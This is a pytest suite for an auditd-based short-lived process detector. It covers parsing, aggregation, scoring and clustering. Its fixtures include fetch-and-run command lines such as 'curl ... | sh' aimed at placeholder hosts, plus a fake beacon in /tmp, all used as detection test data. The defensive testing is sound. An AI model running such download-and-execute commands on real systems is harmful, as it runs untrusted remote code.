"""
Short-lived process detection.

The poller cannot see a process that lives two seconds, which is most of what
matters. These tests cover the two halves of closing that gap: parsing what
auditd actually writes, and scoring it without burying the operator in `sh -c`.

The parser tests use captured audit log text rather than a live auditd, so
they run anywhere — including on a machine with no audit subsystem at all,
which is where this code gets edited.
"""
from __future__ import annotations

import importlib.util
import os

import pytest

from app.triage.rules import score_exec, triage, cluster_key_for


# ---------------------------------------------------------------------------
# load the agent, which is not a package
# ---------------------------------------------------------------------------

AGENT = os.path.join(os.path.dirname(__file__), "..", "..", "agent", "cygnus_agent.py")


@pytest.fixture(scope="module")
def agent():
    spec = importlib.util.spec_from_file_location("cygnus_agent", os.path.abspath(AGENT))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


# Real auditd output shapes. Keep these verbatim: the entire point of the
# parser is that it handles what auditd writes rather than what would be
# convenient, and a tidied-up fixture tests the tidying.
SIMPLE = """\
type=SYSCALL msg=audit(1726761600.123:456): arch=c000003e syscall=59 success=yes exit=0 a0=7ffd a1=7ffd a2=7ffd a3=0 items=2 ppid=1234 pid=5678 auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=3 comm="curl" exe="/usr/bin/curl" subj=unconfined key="siaga_exec"
type=EXECVE msg=audit(1726761600.123:456): argc=3 a0="curl" a1="-s" a2="http://198.51.100.9/x.sh"
type=CWD msg=audit(1726761600.123:456): cwd="/tmp"
type=PATH msg=audit(1726761600.123:456): item=0 name="/usr/bin/curl" inode=123 dev=fd:00
type=PROCTITLE msg=audit(1726761600.123:456): proctitle=6375726C002D73
"""

# An argument auditd chose to hex-encode because it contains spaces. This is
# the normal representation for anything interesting, so a parser that only
# handles quoted values would miss exactly the payloads worth seeing.
HEX_ARG = """\
type=SYSCALL msg=audit(1726761601.500:457): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=999 auid=4294967295 uid=0 gid=0 comm="sh" exe="/usr/bin/dash" key="siaga_exec"
type=EXECVE msg=audit(1726761601.500:457): argc=3 a0="sh" a1="-c" a2=6375726C202D732068747470207C2073680A
type=CWD msg=audit(1726761601.500:457): cwd="/dev/shm"
"""

# One very long argument, split by auditd into indexed chunks. A base64 blob
# passed to `sh -c` looks exactly like this, so the chunked form is the
# interesting case rather than an edge case.
CHUNKED = """\
type=SYSCALL msg=audit(1726761602.000:458): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=1000 auid=0 uid=0 gid=0 comm="bash" exe="/usr/bin/bash" key="siaga_exec"
type=EXECVE msg=audit(1726761602.000:458): argc=3 a0="bash" a1="-c" a2_len=8 a2[0]=6563686F20 a2[1]=6869
"""

FAILED = """\
type=SYSCALL msg=audit(1726761603.000:459): arch=c000003e syscall=59 success=no exit=-2 ppid=1 pid=1001 auid=0 uid=0 gid=0 comm="nope" exe="/tmp/nope" key="siaga_exec"
type=EXECVE msg=audit(1726761603.000:459): argc=1 a0="nope"
"""

OTHER_KEY = """\
type=SYSCALL msg=audit(1726761604.000:460): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=1002 auid=0 uid=0 gid=0 comm="ls" exe="/usr/bin/ls" key="somebody_elses_rule"
type=EXECVE msg=audit(1726761604.000:460): argc=1 a0="ls"
"""


# ---------------------------------------------------------------------------
# parsing
# ---------------------------------------------------------------------------


def test_a_plain_execve_is_reassembled(agent):
    recs = list(agent.parse_audit_execs(SIMPLE.splitlines()))
    assert len(recs) == 1
    r = recs[0]
    assert r["comm"] == "curl"
    assert r["exe"] == "/usr/bin/curl"
    assert r["argv"] == "curl -s http://198.51.100.9/x.sh"
    assert r["cwd"] == "/tmp"
    assert r["pid"] == 5678 and r["ppid"] == 1234
    assert r["uid"] == 0 and r["auid"] == 1000


def test_hex_encoded_arguments_are_decoded(agent):
    r = list(agent.parse_audit_execs(HEX_ARG.splitlines()))[0]
    assert r["argv"] == "sh -c curl -s http | sh\n"
    assert r["cwd"] == "/dev/shm"


def test_a_chunked_argument_is_rejoined_in_order(agent):
    r = list(agent.parse_audit_execs(CHUNKED.splitlines()))[0]
    assert r["argv"] == "bash -c echo hi"


def test_a_failed_exec_is_not_reported(agent):
    """exit=-2 is ENOENT. Nothing ran, so there is nothing to report."""
    assert list(agent.parse_audit_execs(FAILED.splitlines())) == []


def test_records_from_other_audit_rules_are_ignored(agent):
    """
    Someone else's file watches are not ours to ship off the box, and a rule
    somebody added for their own reasons should not start appearing in our
    incidents.
    """
    assert list(agent.parse_audit_execs(OTHER_KEY.splitlines())) == []


def test_several_events_interleaved_with_noise(agent):
    noise = "type=SERVICE_START msg=audit(1726761599.000:400): pid=1 uid=0 unit=cron\n"
    text = noise + SIMPLE + noise + HEX_ARG + CHUNKED
    recs = list(agent.parse_audit_execs(text.splitlines()))
    assert [r["comm"] for r in recs] == ["curl", "sh", "bash"]


def test_numeric_fields_are_not_hex_decoded(agent):
    """
    `arch=c000003e` is valid hex and decoding it would produce three bytes of
    nonsense. Text fields are decoded, numeric ones are not, and the split is
    by field rather than by guessing from the value.
    """
    r = list(agent.parse_audit_execs(SIMPLE.splitlines()))[0]
    assert r["pid"] == 5678          # not a decoded string
    assert r["exe"] == "/usr/bin/curl"


def test_a_truncated_final_record_does_not_crash(agent):
    """The log is being appended to while we read it. The tail is often half."""
    text = SIMPLE + "type=SYSCALL msg=audit(1726761605.000:461): arch=c000"
    recs = list(agent.parse_audit_execs(text.splitlines()))
    assert len(recs) == 1


def test_the_record_limit_is_honoured(agent):
    many = SIMPLE * 50
    recs = list(agent.parse_audit_execs(many.splitlines(), limit=3))
    assert len(recs) <= 3


def test_a_quote_in_an_argument_cannot_desynchronise_the_parser(agent):
    """
    argv is attacker-controlled. auditd hex-encodes anything containing a
    quote or a space precisely so a parser cannot be walked off the rails by
    a crafted argument, and this asserts we inherit that property instead of
    re-introducing the hole.
    """
    payload = 'sh -c "x" type=SYSCALL msg=audit(1.0:1): comm="fake"'
    hexed = payload.encode().hex()
    text = (
        'type=SYSCALL msg=audit(1726761606.000:462): arch=c000003e syscall=59 '
        'success=yes exit=0 ppid=1 pid=1 auid=0 uid=0 gid=0 comm="sh" '
        'exe="/usr/bin/dash" key="siaga_exec"\n'
        f'type=EXECVE msg=audit(1726761606.000:462): argc=1 a0={hexed}\n'
    )
    recs = list(agent.parse_audit_execs(text.splitlines()))
    assert len(recs) == 1, "the crafted argument did not fabricate a second record"
    assert recs[0]["comm"] == "sh"
    assert "fake" in recs[0]["argv"]     # as data, where it belongs


# ---------------------------------------------------------------------------
# the collector: aggregation, offsets, and saying so when it cannot see
# ---------------------------------------------------------------------------


def _syscall(serial, *, comm, exe, argv, uid=0, ppid=1, cwd=None, key="siaga_exec"):
    hexed = argv.encode().hex()
    out = [
        f'type=SYSCALL msg=audit(1726761600.000:{serial}): arch=c000003e '
        f'syscall=59 success=yes exit=0 ppid={ppid} pid={serial} auid=0 uid={uid} '
        f'gid=0 comm="{comm}" exe="{exe}" key="{key}"',
        f'type=EXECVE msg=audit(1726761600.000:{serial}): argc=1 a0={hexed}',
    ]
    if cwd:
        out.append(f'type=CWD msg=audit(1726761600.000:{serial}): cwd="{cwd}"')
    return out


class _Cfg:
    server_id = "00000000-0000-0000-0000-000000000000"
    watch_paths: list = []
    webroots = ["/var/www", "/home/*/public_html"]


@pytest.fixture
def collector(agent, tmp_path, monkeypatch):
    """A Collector wired to a fake audit log and a throwaway state db."""
    logpath = tmp_path / "audit.log"
    logpath.write_text("")
    monkeypatch.setattr(agent, "AUDIT_LOG_PATHS", (str(logpath),))

    def build():
        state = agent.State(str(tmp_path / "state.db"))
        c = agent.Collector(_Cfg(), state)
        return c

    return logpath, build


def test_the_collector_aggregates_and_reports_only_what_earns_a_slot(collector, agent):
    logpath, build = collector
    lines = []
    for i in range(30):                       # a beacon
        lines += _syscall(1000 + i, comm="kworker", exe="/tmp/.x/kworker (deleted)",
                          argv="/tmp/.x/kworker -d", cwd="/tmp")
    for i in range(200):                      # ordinary noise
        lines += _syscall(3000 + i, comm="systemctl", exe="/usr/bin/systemctl",
                          argv="systemctl is-active nginx")
    logpath.write_text("\n".join(lines) + "\n")

    c = build()
    c.stage("collect_execs", c.collect_execs)
    c.state.commit()

    assert c.exec_monitor == "auditd"
    assert c.exec_records == 230
    assert c.exec_shapes_seen == 2
    # 200 identical systemctl execs are one shape, and that shape earns
    # nothing. Reporting them would be 200 events saying a server is running.
    assert c.exec_shapes_reported == 1
    assert len(c.events) == 1

    ev = c.events[0]["data"]
    assert ev["exec_count"] == 30
    assert ev["new_to_this_host"] is True
    assert set(ev["reasons"]) >= {"exe_deleted", "from_volatile_dir"}


def test_a_second_run_reads_only_new_lines_and_remembers_the_shape(collector, agent):
    logpath, build = collector
    first = _syscall(1, comm="x", exe="/tmp/x", argv="/tmp/x", cwd="/tmp")
    logpath.write_text("\n".join(first) + "\n")

    c1 = build()
    c1.stage("collect_execs", c1.collect_execs)
    c1.state.commit()
    assert c1.exec_records == 1
    assert c1.events[0]["data"]["new_to_this_host"] is True

    with open(logpath, "a") as fh:
        fh.write("\n".join(_syscall(2, comm="x", exe="/tmp/x",
                                    argv="/tmp/x", cwd="/tmp")) + "\n")

    c2 = build()
    c2.stage("collect_execs", c2.collect_execs)
    c2.state.commit()

    # One new record, not two: the offset held.
    assert c2.exec_records == 1
    ev = c2.events[0]["data"]
    # And the host now knows it has run this before, which is the difference
    # between "new tool appeared today" and "this has run for months".
    assert ev["new_to_this_host"] is False
    assert ev["total_count_ever"] == 2


def test_a_missing_audit_log_is_reported_not_silently_zero(collector, agent, monkeypatch):
    """
    The failure this whole health field exists for. A box with no auditd
    produces no exec events, which is indistinguishable from a quiet box
    unless the agent says which it is.
    """
    _, build = collector
    monkeypatch.setattr(agent, "AUDIT_LOG_PATHS", ("/nonexistent/audit.log",))
    c = build()
    c.stage("collect_execs", c.collect_execs)
    assert c.exec_monitor == "unavailable:no_audit_log"
    assert c.events == []


def test_a_readable_log_with_no_matching_records_says_so(collector, agent):
    """auditd is running, but nobody loaded our rule."""
    logpath, build = collector
    logpath.write_text("\n".join(
        _syscall(1, comm="ls", exe="/usr/bin/ls", argv="ls", key="someone_else")
    ) + "\n")
    c = build()
    c.stage("collect_execs", c.collect_execs)
    assert c.exec_monitor == "idle:no_matching_records"


def test_an_unreadable_log_reports_the_reason(collector, agent, monkeypatch):
    """
    audit.log is 0600 root. An agent running unprivileged gets EACCES, and
    "not allowed to look" needs a different fix from "nothing to see".
    """
    logpath, build = collector
    logpath.write_text("\n".join(_syscall(1, comm="x", exe="/tmp/x", argv="/tmp/x")) + "\n")

    real_open = open

    def denied(p, *a, **kw):
        if str(p) == str(logpath):
            raise PermissionError(13, "Permission denied")
        return real_open(p, *a, **kw)

    monkeypatch.setattr("builtins.open", denied)
    c = build()
    c.stage("collect_execs", c.collect_execs)
    assert c.exec_monitor == "unavailable:Permission denied"


def test_a_huge_backlog_is_skipped_and_the_gap_is_declared(collector, agent, monkeypatch):
    """
    An agent that was down for a day must not try to parse a day of a busy
    box's audit log. A gap somebody can see beats a collection that never
    finishes — but it must be visible, not silent.
    """
    logpath, build = collector
    monkeypatch.setattr(agent, "MAX_AUDIT_BYTES", 4096)

    lines = []
    for i in range(400):
        lines += _syscall(5000 + i, comm="x", exe="/tmp/x", argv=f"/tmp/x {i}", cwd="/tmp")
    logpath.write_text("\n".join(lines) + "\n")
    assert logpath.stat().st_size > 8192

    c = build()
    c.stage("collect_execs", c.collect_execs)
    assert c.exec_bytes_skipped > 0
    assert c.exec_monitor == "auditd"        # it did see something


def test_rotation_does_not_re_read_a_whole_file(collector, agent):
    logpath, build = collector
    logpath.write_text("\n".join(
        _syscall(1, comm="x", exe="/tmp/x", argv="/tmp/x", cwd="/tmp")) + "\n")
    c1 = build()
    c1.stage("collect_execs", c1.collect_execs)
    c1.state.commit()
    assert c1.exec_records == 1

    # Rotate: same path, new inode, content the agent has never seen.
    logpath.unlink()
    logpath.write_text("\n".join(
        _syscall(2, comm="y", exe="/tmp/y", argv="/tmp/y", cwd="/tmp")) + "\n")

    c2 = build()
    c2.stage("collect_execs", c2.collect_execs)
    c2.state.commit()
    # Starts at the end of the rotated file. One window is lost; an hour of
    # duplicate incidents is not created. That is the intended trade and this
    # test pins it so a future change has to argue with it.
    assert c2.exec_records == 0


def test_a_crashing_exec_stage_still_reports_itself(collector, agent, monkeypatch):
    """
    Same guarantee the other stages have: a stage that dies says so rather
    than looking like a quiet one.
    """
    logpath, build = collector
    logpath.write_text("\n".join(_syscall(1, comm="x", exe="/tmp/x", argv="/tmp/x")) + "\n")
    monkeypatch.setattr(agent, "parse_audit_execs",
                        lambda *a, **kw: (_ for _ in ()).throw(RuntimeError("boom")))
    c = build()
    c.stage("collect_execs", c.collect_execs)
    assert "collect_execs" in c.failed_stages
    assert any(e["data"]["event_type"] == "agent_error" for e in c.events)


def test_stage_budgets_still_sum_to_the_collection_cap(agent):
    """
    The borrow rule in _budget_allows depends on this equality. Adding a
    stage without adjusting the others would silently give every stage less
    than its stated floor — which is the bug the budgets were introduced to
    fix in the first place.
    """
    assert sum(agent.STAGE_BUDGETS.values()) == agent.MAX_EVENTS_PER_COLLECTION


MIGRATION_MARKER = "# migration from the siaga-era install"


def test_the_collector_still_declares_no_new_subprocess_surface(agent):
    """
    The read-only claim in the agent's header is the thing a reviewer checks.
    Exec monitoring reads a log; it must not have introduced a new way for
    the collector to run commands.

    The region checked ends at the migration section. `migrate` is allowed to
    shell out -- see the next test for how narrowly -- because disabling a
    systemd timer requires systemctl and there is no in-process equivalent.
    It is a subcommand an operator invokes once, by hand, and nothing on the
    `run` path reaches it.
    """
    src = open(os.path.abspath(AGENT), encoding="utf-8").read()
    body = src.split("class PackageIndex", 1)[1]
    after = body.split("class Collector", 1)[1]
    collector_and_shipping, marker, _migration = after.partition(MIGRATION_MARKER)

    assert marker, (
        "the migration section marker moved. This test needs to know where "
        "the collector ends and the migration begins; without it the check "
        "below would silently cover nothing."
    )
    assert "subprocess" not in collector_and_shipping, (
        "the collector itself must not shell out"
    )


def test_migration_may_only_shell_out_to_systemctl(agent):
    """
    The one permitted exception, pinned.

    If a future change adds `subprocess.run(["rm", ...])` or anything else to
    the migration path, this fails. The point of allowing systemctl is to stop
    the old timer before copying its state database -- not to open a general
    licence to run commands as root.
    """
    import re

    src = open(os.path.abspath(AGENT), encoding="utf-8").read()
    _before, marker, migration = src.partition(MIGRATION_MARKER)
    assert marker, "migration section marker not found"

    calls = re.findall(r"subprocess\.\w+\(\s*\[?\s*([^,\]\)]*)", migration)
    assert calls, (
        "no subprocess call found in the migration section. If the systemctl "
        "call was removed, remove this test with it rather than leaving a "
        "guard that asserts nothing."
    )
    unexpected = [c for c in calls if "systemctl" not in c]
    assert not unexpected, f"migration shells out to more than systemctl: {unexpected}"


# ---------------------------------------------------------------------------
# scoring
# ---------------------------------------------------------------------------


def _exec(**kw):
    base = {
        "event_type": "process_exec",
        "exe_path": "/usr/bin/curl",
        "comm": "curl",
        "argv": "curl -s http://x/y",
        "uid": 0,
        "username": "root",
        "exec_count": 1,
        "reasons": [],
        "exe_deleted": False,
        "under_webroot": False,
        "pkg_managed": True,
        "new_to_this_host": False,
    }
    base.update(kw)
    return base


def test_an_ordinary_shell_invocation_scores_nothing():
    """
    The rule that would sink this feature. Cron runs one `sh -c` per job and
    systemd runs one per unit, so a box with twenty cron entries produces
    hundreds of these an hour. If inline code alone scored, every server
    would open incidents forever and the tool would be turned off.
    """
    e = _exec(comm="sh", exe_path="/usr/bin/dash",
              argv="sh -c /usr/local/bin/backup.sh", reasons=["inline_code"])
    assert score_exec(e, known=False) == []


def test_inline_code_that_fetches_and_runs_does_score():
    e = _exec(comm="sh", exe_path="/usr/bin/dash",
              argv="sh -c curl -s http://198.51.100.9/x | sh",
              reasons=["inline_code"])
    codes = {s.code for s in score_exec(e, known=False)}
    assert "exec_inline_downloader" in codes


def test_executing_from_tmp_scores_even_when_the_baseline_knows_it():
    """
    Ungated on purpose. A baseline learned during an active compromise
    records the attacker's tooling as normal, so "we have seen this before"
    is not evidence that it is fine.
    """
    e = _exec(exe_path="/tmp/.x/kworker", comm="kworker",
              argv="/tmp/.x/kworker", reasons=["from_volatile_dir"])
    codes = {s.code for s in score_exec(e, known=True)}
    assert "exec_from_temp" in codes


def test_an_explicit_human_suppression_is_honoured():
    """
    The counterpart: a rule that ignores the learned baseline must still be
    silenceable by a person, or it can never be turned off and gets ignored.
    """
    e = _exec(exe_path="/tmp/.x/kworker", comm="kworker",
              argv="/tmp/.x/kworker", reasons=["from_volatile_dir"])
    assert score_exec(e, known=False, suppressed=True) == []


def test_a_deleted_binary_is_the_strongest_single_signal():
    e = _exec(exe_path="/tmp/x (deleted)", comm="x", argv="/tmp/x",
              exe_deleted=True, reasons=["exe_deleted", "from_volatile_dir"])
    sigs = score_exec(e, known=False)
    assert max(s.weight for s in sigs) >= 60


def test_corroborating_signals_never_fire_alone():
    """
    Repetition, unpackaged binaries and novelty are all ordinary on a healthy
    server. Each adds weight to something already suspicious; none may open
    an incident by itself, or a locally compiled tool running on a timer
    becomes a nightly alert.
    """
    for extra in (
        {"exec_count": 500},
        {"pkg_managed": False, "exe_path": "/usr/local/bin/mytool"},
        {"new_to_this_host": True},
    ):
        assert score_exec(_exec(**extra), known=False) == [], extra


def test_repetition_adds_weight_to_something_already_suspicious():
    quiet = _exec(exe_path="/tmp/beacon", argv="/tmp/beacon",
                  reasons=["from_volatile_dir"], exec_count=1)
    loud = dict(quiet, exec_count=200)
    assert sum(s.weight for s in score_exec(loud, known=False)) > \
           sum(s.weight for s in score_exec(quiet, known=False))


def test_unpackaged_only_counts_inside_a_system_directory():
    """
    Unpackaged binaries in /usr/local are how every locally built tool looks.
    The signal is a binary wearing a *system* directory it did not come from.
    """
    e = _exec(exe_path="/tmp/x", argv="/tmp/x", pkg_managed=False,
              reasons=["from_volatile_dir", "unpackaged"])
    assert "exec_unpackaged" not in {s.code for s in score_exec(e, known=False)}

    e2 = _exec(exe_path="/usr/bin/ps", comm="ps", argv="ps aux",
               pkg_managed=False, exe_deleted=True,
               reasons=["exe_deleted", "unpackaged"])
    assert "exec_unpackaged" in {s.code for s in score_exec(e2, known=False)}


def test_pkg_managed_unknown_is_never_scored():
    """
    None means "could not ask" — no rpm, no dpkg, budget exhausted. Scoring
    it as suspicious lights up every container image in existence.
    """
    e = _exec(exe_path="/usr/bin/ps", comm="ps", argv="ps aux",
              pkg_managed=None, exe_deleted=True, reasons=["exe_deleted"])
    assert "exec_unpackaged" not in {s.code for s in score_exec(e, known=False)}


# ---------------------------------------------------------------------------
# clustering
# ---------------------------------------------------------------------------


def test_two_different_payloads_are_two_clusters():
    """
    Both are `sh -c`. Clustering on the process name would merge them into one
    incident titled "sh" and lose the only part that matters.
    """
    a = _exec(comm="sh", argv="sh -c curl http://a/1 | sh")
    b = _exec(comm="sh", argv="sh -c curl http://b/2 | sh")
    assert cluster_key_for("process_exec", a) != cluster_key_for("process_exec", b)


def test_exec_findings_reach_triage_end_to_end():
    events = [{
        "id": 1,
        "server_id": "s1",
        "event_type": "process_exec",
        "observed_at": "2026-09-20T10:00:00Z",
        "subject": "kworker",
        "payload": _exec(exe_path="/tmp/.x/kworker", comm="kworker",
                         argv="/tmp/.x/kworker -d", username="www-data",
                         reasons=["from_volatile_dir"], exec_count=40),
    }]
    findings = triage(events, lambda d, k: False)
    assert len(findings) == 1
    assert "Short-lived" in findings[0].title
    assert findings[0].score >= 35


def test_nothing_is_scored_during_the_observation_window():
    events = [{
        "id": 1, "server_id": "s1", "event_type": "process_exec",
        "observed_at": "2026-09-20T10:00:00Z", "subject": "x",
        "payload": _exec(exe_path="/tmp/x", argv="/tmp/x",
                         reasons=["from_volatile_dir"]),
    }]
    assert triage(events, lambda d, k: False, observing=True) == []


def test_a_fetch_into_the_temp_directory_itself_is_noticed(collector, agent):
    """
    The off-by-one that hid the most common first step of an intrusion.

    VOLATILE_DIRS carries trailing slashes, which is right for a binary at
    /tmp/x and wrong for a working directory, which is very often exactly
    "/tmp". `"/tmp".startswith("/tmp/")` is False, so `curl` fetching into
    /tmp — install-and-run, step one — matched nothing. The rule read as
    obviously correct and only an end-to-end run showed it.
    """
    logpath, build = collector
    logpath.write_text("\n".join(
        _syscall(1, comm="curl", exe="/usr/bin/curl",
                 argv="curl -s http://198.51.100.9/i.sh", cwd="/tmp")
    ) + "\n")

    c = build()
    c.stage("collect_execs", c.collect_execs)
    assert c.events, "a fetch into /tmp should be reported"
    assert "fetch_from_volatile_cwd" in c.events[0]["data"]["reasons"]


def test_paths_inside_a_volatile_directory_still_match(agent):
    for p in ("/tmp", "/tmp/", "/tmp/.x/kworker", "/dev/shm", "/var/tmp/x"):
        assert agent._in_volatile_dir(p), p
    for p in ("/tmpfoo", "/var/tmpfoo", "/usr/bin/ls", "", None):
        assert not agent._in_volatile_dir(p), p


def test_exec_events_carry_when_they_ran_not_when_we_looked(collector, agent):
    """
    The timeline is the feature that most needs real timestamps, and exec
    records are the events that have them most precisely. Stamping them with
    collection time flattens a two-minute intrusion into a single instant
    with no order in it.
    """
    from datetime import datetime, timezone

    logpath, build = collector
    lines = []
    for n, (serial, when) in enumerate([(1, 1789786499), (2, 1789786504)]):
        hexed = f"/tmp/x{n}".encode().hex()
        lines += [
            f'type=SYSCALL msg=audit({when}.000:{serial}): arch=c000003e '
            f'syscall=59 success=yes exit=0 ppid=1 pid={100+n} auid=0 uid=0 '
            f'gid=0 comm="x{n}" exe="/tmp/x{n}" key="siaga_exec"',
            f'type=EXECVE msg=audit({when}.000:{serial}): argc=1 a0={hexed}',
        ]
    logpath.write_text("\n".join(lines) + "\n")

    c = build()
    c.stage("collect_execs", c.collect_execs)
    stamps = sorted(e["observed_at"] for e in c.events)
    assert len(stamps) == 2
    gap = (datetime.fromisoformat(stamps[1]) - datetime.fromisoformat(stamps[0]))
    assert gap.total_seconds() == 5, "the five seconds between them must survive"

    # And they are the audit record's own times, not now().
    assert datetime.fromisoformat(stamps[0]) == datetime.fromtimestamp(
        1789786499, timezone.utc)


def test_a_shape_carries_enough_pids_to_reconstruct_parentage(collector, agent):
    """
    Aggregating by command destroys the one-pid-per-event relationship.
    Parentage is the only attack-map link the kernel actually recorded, so
    the pids have to survive aggregation or the timeline is all guesswork.
    """
    logpath, build = collector
    lines = []
    for i in range(4):
        lines += _syscall(300 + i, comm="k", exe="/tmp/k", argv="/tmp/k -d",
                          ppid=4243, cwd="/tmp")
    logpath.write_text("\n".join(lines) + "\n")

    c = build()
    c.stage("collect_execs", c.collect_execs)
    d = c.events[0]["data"]
    assert d["exec_count"] == 4
    assert len(d["pids"]) == 4, "every pid in the shape, up to the cap"
    assert d["ppids"] == [4243]
    assert len(d["pids"]) <= 10 and len(d["ppids"]) <= 10
